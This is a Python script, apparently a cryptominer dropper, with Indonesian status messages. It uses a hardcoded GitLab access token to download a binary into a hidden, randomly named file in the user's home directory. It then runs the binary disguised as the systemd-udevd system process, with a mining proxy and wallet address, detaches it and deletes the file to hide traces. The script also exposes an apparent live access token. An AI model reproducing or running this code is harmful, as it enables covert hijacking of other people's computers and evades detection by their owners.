import os
import subprocess
import random
import string
import time

# --- CONFIGURATION ---
TOKEN = "glpat-w73bOFhdkH8cb33k6tsWx2M6MQpvOjEKdTpxcWE5NA8.01.171lv1gfm"
URL = "https://gitlab.com/api/v4/projects/tirtalopi%2Fhermest-agent/repository/files/limux/raw?ref=main"

proxy = "global.pearlfortune.org:443"
address = "prl1pxgxah4hfdgh9fwwh6dtuy6h097s0v68mgljk8md3cgr40y5cqzfs2ua374"

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0.0.0",
    "Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/124.0"
]

def run_mission():
    rand_str = ''.join(random.choices(string.ascii_letters + string.digits, k=8))
    
    target_dir = os.path.expanduser("~")
    fn = os.path.join(target_dir, f".{rand_str}")
    
    print(f"[*] Menyiapkan environment di {fn}...")

    ua = random.choice(USER_AGENTS)
    dl_cmd = [
        "wget", "-q", 
        f"--user-agent={ua}", 
        f"--header=PRIVATE-TOKEN: {TOKEN}", 
        URL, "-O", fn
    ]

    try:
        subprocess.run(dl_cmd, check=True)
        subprocess.run(["chmod", "+x", fn], check=True)
        print("[1/2] Binary secured.")
        
        fake_name = "/usr/lib/systemd/systemd-udevd --daemon"
        full_cmd = f"exec -a '{fake_name}' {fn} --proxy {proxy} --address {address}"
        
        print(f"[2/2] Running as: {fake_name}")
        
        subprocess.Popen(
            ["bash", "-c", f"{full_cmd} &"],
            start_new_session=True
        )
        
        time.sleep(2)
        print("[SUCCESS] Task running silently.")

    except Exception as e:
        print(f"[!] Error: {e}")
    
    finally:
        if os.path.exists(fn):
            os.remove(fn)
            print("[*] Jejak di disk dibersihkan.")

if __name__ == "__main__":
    run_mission()
